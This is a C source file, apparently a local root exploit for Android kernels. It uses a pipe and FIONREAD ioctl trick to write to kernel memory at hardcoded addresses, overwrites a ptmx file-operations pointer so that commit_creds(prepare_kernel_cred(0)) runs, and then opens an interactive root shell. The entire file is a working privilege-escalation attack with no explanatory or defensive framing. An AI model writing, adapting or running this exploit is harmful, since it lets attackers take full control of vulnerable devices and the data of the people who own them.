#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <errno.h>
#include <string.h>

#define PTMX_DEVICE "/dev/ptmx"
#define PTMX_FOPS 0xc079e8e8UL
#define COMMIT_CREDS 0xc00c0178UL
#define PREPARE_KERNEL_CRED 0xc00c002cUL

typedef void *(*prepare_kernel_cred_t)(void *);
typedef int (*commit_creds_t)(void *);

void get_root(void)
{
    ((commit_creds_t)COMMIT_CREDS)(((prepare_kernel_cred_t)PREPARE_KERNEL_CRED)(0));
}

static int pipe_write_value_at_address(unsigned long address, void *value)
{
    char data[4];
    int pfd[2];
    int i;

    *(unsigned int *)&data = (unsigned int)value;

    if (pipe(pfd) == -1) {
        perror("pipe");
        return 0;
    }

    for (i = 0; i < (int)sizeof(data); i++) {
        char buf[256];
        buf[0] = 0;

        if (data[i]) {
            if (write(pfd[1], buf, data[i]) != data[i]) {
                perror("write");
                break;
            }
        }

        if (ioctl(pfd[0], FIONREAD, (void *)(address + i)) == -1) {
            perror("ioctl");
            break;
        }

        if (data[i]) {
            if (read(pfd[0], buf, sizeof(buf)) != data[i]) {
                perror("read");
                break;
            }
        }
    }

    close(pfd[0]);
    close(pfd[1]);
    return i == (int)sizeof(data);
}

int main(void)
{
    int fd;

    setbuf(stdout, NULL);
    printf("ptmx_fops=%08lx commit=%08lx prepare=%08lx get_root=%08lx\n",
           (unsigned long)PTMX_FOPS, (unsigned long)COMMIT_CREDS,
           (unsigned long)PREPARE_KERNEL_CRED, (unsigned long)get_root);

    if (!pipe_write_value_at_address(PTMX_FOPS + 0x38, (void *)get_root)) {
        printf("write failed\n");
        return 1;
    }

    fd = open(PTMX_DEVICE, O_RDWR);
    if (fd < 0) {
        perror("open ptmx");
        return 1;
    }
    fsync(fd);
    close(fd);

    printf("uid=%d gid=%d\n", getuid(), getgid());
    if (getuid() != 0) {
        printf("root failed\n");
        return 1;
    }

    system("/system/bin/sh -i");
    return 0;
}
